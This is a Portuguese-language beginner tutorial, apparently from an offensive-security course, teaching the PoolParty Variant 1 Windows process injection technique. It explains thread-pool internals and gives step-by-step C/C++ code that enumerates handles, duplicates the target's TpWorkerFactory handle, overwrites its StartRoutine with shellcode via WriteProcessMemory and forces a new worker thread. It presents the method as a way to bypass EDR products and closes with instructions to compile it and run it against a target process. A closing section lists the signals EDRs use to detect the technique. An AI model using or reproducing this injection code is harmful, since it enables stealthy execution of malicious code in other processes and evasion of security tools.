# 📘 5.7 — PoolParty: Injeção via Pool de Threads (Variante 1) — Nível Iniciante

> **Objetivo:** Entender o que é o PoolParty, por que ele é diferente da injeção clássica (não usa `CreateRemoteThread`), como funciona a **Variante 1** (sobrescrever o `StartRoutine` da `TpWorkerFactory`), e como codar os 6 passos. Escrito para quem nunca ouviu falar de pool de threads, de `TpWorkerFactory` ou de `StartRoutine`.

---

## 🧩 1. O Conceito (com suas palavras)

O **PoolParty** é uma família de **9 técnicas de injeção de processo** que exploram a **API do Pool de Threads do Windows** para executar shellcode em um processo remoto. A principal característica que distingue o PoolParty da injeção clássica é **como a thread é criada**: em vez de ser chamada `CreateRemoteThread` a partir do processo do atacante, o **próprio gerenciador de pool de threads do kernel** cria a thread de execução. O atacante **nunca cria uma thread diretamente no alvo**.

A **Variante 1** sobrescreve especificamente o **`StartRoutine`** — o endereço da **fábrica de threads de trabalho** do pool de threads do processo alvo. Essa é a função que **todas as threads de trabalho executam** quando são criadas.

**Por que isso importa?**
Porque a injeção clássica (`CreateRemoteThread`) é **facilmente detectada** por EDRs. O PoolParty **não usa `CreateRemoteThread`**: a thread é criada pelo **kernel**, e o **contexto do criador** é o **pool de threads**, não o processo do atacante. Isso **burla** produtos de segurança que detectam especificamente a criação de threads entre processos a partir do handle do processo do atacante.

**Analogia:** A injeção clássica é como **você mesmo instalar uma câmera** na casa da vítima (o EDR vê você entrando). O PoolParty é como **contratar o carteiro** (o kernel) para entregar a câmera: o EDR vê o carteiro (o pool de threads), não você.

---

## 🧠 2. A Lógica: Como o PoolParty Funciona (Passo a Passo)

### 2.1 A Arquitetura do Pool de Threads do Windows

Todo processo que usa o pool de threads tem uma **`TP_POOL`** (modo usuário) apoiada por um **objeto do kernel** chamado **`TpWorkerFactory`**.

```
Process
└── TP_POOL  (user-mode thread pool handle)
    └── TpWorkerFactory  (kernel object)
        ├── StartRoutine    <- função que todas as novas workers executam
        ├── StartParameter  <- parâmetro passado ao StartRoutine
        ├── TotalWorkerCount
        ├── ThreadMinimum
        ├── ThreadMaximum
        └── Worker threads (TpWorkerThread → StartRoutine)
```

Quando o kernel precisa de **mais workers** (por exemplo, devido a uma necessidade `ThreadMinimum > TotalWorkerCount`), ele cria uma **nova thread** dentro do processo alvo, com **`StartRoutine`** como ponto de entrada. **Nenhuma chamada de API em espaço de usuário é necessária** por parte do atacante — o **kernel cria a thread de forma autônoma**.

O padrão de `StartRoutine` é **`TppWorkerThread`**, uma função interna da `ntdll`. A **Variante 1** sobrescreve esse endereço no próprio local.

### 2.2 As 9 Variantes do PoolParty

| Variante | Alvo | Método |
| :--- | :--- | :--- |
| **V1** | Endereço `StartRoutine` | Sobrescrever com ponteiro de shellcode. |
| V2 | Campo `StartParameter` | Sobrescrever com parâmetro personalizado. |
| V3 | Ponteiro de contexto de fábrica | Sobrescrever estrutura de contexto. |
| V4 | Item de trabalho `TP_TIMER` | Inserir item de trabalho malicioso. |
| V5 | Item de trabalho `TP_WAIT` | Inserir item de trabalho malicioso. |
| V6 | Item de trabalho `TP_IO` | Inserir item de trabalho malicioso. |
| V7 | Item de trabalho `TP_ALPC` | Inserir mensagem via porta ALPC. |
| V8 | Item de trabalho `TP_JOB` | Inserir item de trabalho malicioso. |
| V9 | Item de trabalho `TP_DIRECT` | Inserir item de trabalho malicioso. |

**Esta lição aborda a Variante 1 (Sobrescrita da Rotina Inicial).**

### 2.3 Os 6 Passos da Variante 1

**Passo 1 — Enumere todos os handles do sistema:**
```c
NtQuerySystemInformation(16, pSHI, ulSize, NULL);
```
Retorna `SYSTEM_HANDLE_INFORMATION` (um array de `SYSTEM_HANDLE_TABLE_ENTRY_INFO`):
```c
typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT  UniqueProcessId;    // PID do processo dono
    USHORT  CreatorBackTraceIndex;
    UCHAR   ObjectTypeIndex;
    UCHAR   HandleAttributes;
    USHORT  HandleValue;        // valor do handle no processo dono
    PVOID   Object;             // endereço do objeto no kernel
    ULONG   GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO;
```
Filtre as entradas por `UniqueProcessId == targetPid`. Cada handle no processo alvo é um candidato.

**Passo 2 — Duplique cada handle:**
```c
DuplicateHandle(hTargetProcess,
    (HANDLE)(ULONG_PTR)entry.HandleValue,
    GetCurrentProcess(),
    &hDup,
    0, FALSE,
    DUPLICATE_SAME_ACCESS
);
```
O handle duplicado agora está **no nosso processo**, com os mesmos direitos de acesso que tinha no alvo.

**Passo 3 — Identifique o handle `TpWorkerFactory`:**
```c
NtQueryObject(hDup, ObjectTypeInformation, buffer, size, &size);
// Verifica se buffer->TypeName.Buffer == L"TpWorkerFactory"
```
`NtQueryObject` retorna o **nome do tipo do objeto do kernel**. Estamos procurando por `TpWorkerFactory`. Todos os outros tipos de handle são descartados e fechados.

**Passo 4 — Leia o endereço `StartRoutine`:**
```c
NtQueryInformationWorkerFactory(hWorkerFactory,
    WorkerFactoryBasicInformation,
    &wfbi, sizeof(wfbi), &returned);
```
`WORKER_FACTORY_BASIC_INFORMATION.StartRoutine` retorna o **endereço do ponto de entrada da thread de trabalho** no espaço de endereço virtual do processo alvo. É esse o endereço que sobrescrevemos.

`TotalWorkerCount` indica quantas threads estão atualmente ativas no pool — informação usada na Etapa 6.

**Passo 5 — Sobrescreva a `StartRoutine`:**
```c
VirtualProtectEx(hProcess, wfbi.StartRoutine, shellcodeSize,
                 PAGE_EXECUTE_READWRITE, &oldProtect);
WriteProcessMemory(hProcess, wfbi.StartRoutine,
                   g_Shellcode, shellcodeSize, &written);
VirtualProtectEx(hProcess, wfbi.StartRoutine, shellcodeSize,
                 oldProtect, &oldProtect);
```
O **shellcode sobrescreve os bytes da `TppWorkerThread`** na memória do alvo. O endereço da função original agora aponta para o **nosso shellcode**.

**Passo 6 — Force uma nova thread de trabalho:**
```c
ULONG ulNewMin = wfbi.TotalWorkerCount + 1;
NtSetInformationWorkerFactory(hWorkerFactory,
    WorkerFactoryThreadMinimum,
    &ulNewMin, sizeof(ulNewMin));
```
A elevação de `ThreadMinimum` acima de `TotalWorkerCount` sinaliza ao kernel que o pool precisa de **mais threads**. O kernel cria uma **nova thread de trabalho** no processo alvo. O **ponto de entrada** dessa thread é `StartRoutine` — que agora é o **nosso shellcode**.

**O kernel cria essa thread. O atacante não chama `CreateRemoteThread`.** A origem da thread é o **gerenciador de pool de threads (`ntoskrnl.exe`)**, não o processo do atacante.

### 2.4 Estruturas-Chave

```c
typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    LARGE_INTEGER Timeout;
    LARGE_INTEGER RetryTimeout;
    LARGE_INTEGER IdleTimeout;
    BOOLEAN       Paused;
    BOOLEAN       TimerSet;
    BOOLEAN       QueuedToExWorker;
    BOOLEAN       MayCreate;
    BOOLEAN       CreateInProgress;
    BOOLEAN       InsertedIntoQueue;
    BOOLEAN       Shutdown;
    ULONG         BindingCount;
    ULONG         ThreadMinimum;
    ULONG         ThreadMaximum;
    ULONG         PendingWorkerCount;
    ULONG         WaitingWorkerCount;
    ULONG         TotalWorkerCount;     // <-- contagem atual de threads vivas
    ULONG         ReleaseCount;
    LONGLONG      InfiniteWaitGoal;
    PVOID         StartRoutine;         // <-- endereço que sobrescrevemos
    PVOID         StartParameter;
    HANDLE        ProcessId;
    SIZE_T        StackReserve;
    SIZE_T        StackCommit;
    NTSTATUS      LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION;
```

**Valores relevantes de `WORKERFACTORYINFOCLASS`:**
- `WorkerFactoryBasicInformation = 7` (lê `StartRoutine` + contagens).
- `WorkerFactoryThreadMinimum = 4` (escreve para acionar a criação de thread).

### 2.5 As APIs NT Usadas

| Função | Finalidade |
| :--- | :--- |
| `NtQuerySystemInformation(16, ...)` | Enumera todos os handles abertos em todo o sistema. |
| `NtQueryObject(ObjectTypeInformation)` | Obtém o nome do tipo do objeto do kernel. |
| `NtQueryInformationWorkerFactory` | Lê o estado da fábrica, incluindo a `StartRoutine`. |
| `NtSetInformationWorkerFactory` | Define `ThreadMinimum` para acionar a criação de threads. |

**Todas as quatro são funções NT não documentadas ou parcialmente documentadas**, resolvidas via `GetProcAddress` da `ntdll`.

### 2.6 Por Que Isso Evita o `CreateRemoteThread`?

A injeção clássica cria uma thread **explicitamente**:
```c
CreateRemoteThread(hProcess, NULL, 0, shellcodeAddr, NULL, 0, NULL);
```
Essa chamada é:
- **Visível** nos rastreamentos da API.
- **Gatilho** de `ObRegisterCallbacks` para criação de handles de thread.
- **Dispara** `PsSetCreateThreadNotifyRoutine` com o **processo do atacante** como contexto criador.
- **Registra** `NtCreateThreadEx` no ETW-TI com o flag de processo cruzado ativado.

A **Variante 1 do PoolParty** aciona a criação de threads através de:
```c
NtSetInformationWorkerFactory(hWorkerFactory, WorkerFactoryThreadMinimum, &N, sizeof(N));
```
Em seguida, o **kernel** cria a thread **internamente**. Os sinais observáveis **mudam**:
- **Não** há `CreateRemoteThread` / `NtCreateThreadEx` chamado pelo atacante.
- `PsSetCreateThreadNotifyRoutine` **ainda dispara**, mas o **contexto do criador** é o **pool de threads**.
- O **endereço inicial** da thread está em uma região de memória que **não faz parte da imagem** (mas ainda é detectável).

**A etapa de duplicação do handle (`DuplicateHandle`) é o sinal mais distintivo.**

---

## 💻 3. O Código: PoolParty Variante 1 (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
// Passo 1: Enumerar os handles do sistema
SYSTEM_HANDLE_INFORMATION* pSHI = NULL;
DWORD ulSize = 0;
NtQuerySystemInformation(16, NULL, 0, &ulSize);
pSHI = (SYSTEM_HANDLE_INFORMATION*)malloc(ulSize);
NtQuerySystemInformation(16, pSHI, ulSize, NULL);

// Passo 2: Duplicar cada handle do processo alvo
for (DWORD i = 0; i < pSHI->HandleCount; i++) {
    if (pSHI->Handles[i].UniqueProcessId != targetPid) continue;

    HANDLE hDup = NULL;
    DuplicateHandle(hTargetProcess,
        (HANDLE)(ULONG_PTR)pSHI->Handles[i].HandleValue,
        GetCurrentProcess(),
        &hDup,
        0, FALSE, DUPLICATE_SAME_ACCESS);

    // Passo 3: Identificar o handle TpWorkerFactory
    BYTE typeBuffer[256];
    NtQueryObject(hDup, ObjectTypeInformation, typeBuffer, sizeof(typeBuffer), NULL);
    UNICODE_STRING* typeName = (UNICODE_STRING*)typeBuffer;
    if (wcscmp(typeName->Buffer, L"TpWorkerFactory") == 0) {
        // Passo 4: Ler o StartRoutine
        WORKER_FACTORY_BASIC_INFORMATION wfbi = {};
        NtQueryInformationWorkerFactory(hDup, WorkerFactoryBasicInformation, &wfbi, sizeof(wfbi), NULL);

        // Passo 5: Sobrescrever o StartRoutine
        DWORD oldProtect;
        VirtualProtectEx(hTargetProcess, wfbi.StartRoutine, shellcodeSize, PAGE_EXECUTE_READWRITE, &oldProtect);
        WriteProcessMemory(hTargetProcess, wfbi.StartRoutine, shellcode, shellcodeSize, NULL);
        VirtualProtectEx(hTargetProcess, wfbi.StartRoutine, shellcodeSize, oldProtect, &oldProtect);

        // Passo 6: Forçar uma nova thread de trabalho
        ULONG ulNewMin = wfbi.TotalWorkerCount + 1;
        NtSetInformationWorkerFactory(hDup, WorkerFactoryThreadMinimum, &ulNewMin, sizeof(ulNewMin));

        CloseHandle(hDup);
        break;
    }
    CloseHandle(hDup);
}
```

**O que cada linha faz:**
- `NtQuerySystemInformation(16, ...)` → enumera todos os handles do sistema.
- `for (i = 0; i < HandleCount; i++)` → percorre cada handle.
- `if (UniqueProcessId != targetPid) continue;` → filtra pelo processo alvo.
- `DuplicateHandle(...)` → duplica o handle para o nosso processo.
- `NtQueryObject(..., ObjectTypeInformation, ...)` → obtém o **tipo** do objeto.
- `wcscmp(typeName->Buffer, L"TpWorkerFactory") == 0` → verifica se é o handle `TpWorkerFactory`.
- `NtQueryInformationWorkerFactory(...)` → lê o `StartRoutine` e as contagens.
- `VirtualProtectEx(...)` → torna a região gravável.
- `WriteProcessMemory(...)` → sobrescreve o `StartRoutine` com o shellcode.
- `VirtualProtectEx(...)` → restaura a proteção.
- `NtSetInformationWorkerFactory(..., WorkerFactoryThreadMinimum, ...)` → força o kernel a criar uma nova thread.
- `CloseHandle(hDup)` → libera o handle duplicado.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, linkando `ntdll.lib`).
2. **Rode** o programa com um processo alvo (ex: `notepad.exe`).
3. **Verifique** se o shellcode executou (ex: se o shellcode abre a calculadora, a calculadora deve abrir).
4. **Abra o Process Explorer** e veja o processo alvo. A **nova thread** deve aparecer.
5. **Conclusão:** Se o shellcode executou, mas **não** houve `CreateRemoteThread`, você **entendeu** o PoolParty.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O `NtQuerySystemInformation` falha:** verifique se o buffer é grande o suficiente.
- **O `NtQueryObject` não encontra o `TpWorkerFactory`:** o processo alvo pode **não ter** um pool de threads ativo. A maioria dos processos modernos tem, mas alguns processos muito simples não têm.
- **O shellcode não executa:** verifique se o `StartRoutine` foi **realmente** sobrescrito e se o `NtSetInformationWorkerFactory` foi chamado com o valor correto de `ThreadMinimum`.
- **O EDR vê:** a chamada `WriteProcessMemory` **ainda está presente** e é o **indicador isolado mais confiável**. A **duplicação de handles** (`DuplicateHandle`) de um processo para outro é **monitorada** pelos EDRs. O `NtSetInformationWorkerFactory` é uma **chamada de sistema incomum**; a maioria dos EDRs a sinaliza como **anômala**, especialmente quando chamada logo em seguida a `WriteProcessMemory` no mesmo processo de destino. A **manipulação da enumeração de tipos** (`NtQuerySystemInformation(SystemHandleInformation)` combinada com `NtQueryObject`) é um **padrão conhecido** de agentes de ameaças. O `PsSetCreateThreadNotifyRoutine` **ainda dispara** quando a nova thread de trabalho é criada; o **endereço inicial** da thread está em uma região `MEM_PRIVATE` **não associada a nenhum módulo**. O **ETW-TI** ainda registra `NtCreateThreadEx` (a partir da própria chamada do kernel), com o **endereço inicial** na região não pertencente à imagem.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **PoolParty Variante 2:** estude a sobrescrita do `StartParameter` (em vez do `StartRoutine`).
- **PoolParty Variantes 4–9:** estude as variantes baseadas em itens de trabalho (`TP_TIMER`, `TP_WAIT`, `TP_IO`, `TP_ALPC`, `TP_JOB`, `TP_DIRECT`).
- **ETW-TI:** estude como o ETW do kernel registra `NtCreateThreadEx` e `NtSetInformationWorkerFactory`.
- **Process Injection Detection:** estude como os EDRs detectam a injeção de processo (via `WriteProcessMemory`, `DuplicateHandle`, `NtSetInformationWorkerFactory`).

---

## 📋 7. O Que Fazer Agora

1. Copie este bloco para o seu repositório: `Estudo/32-PoolParty.md`.
2. Compile e rode o código do curso.
3. Teste o PoolParty Variante 1 (o shellcode deve executar).
4. Me mande o resultado (o shellcode executou?).
5. Me pergunte o que não entendeu.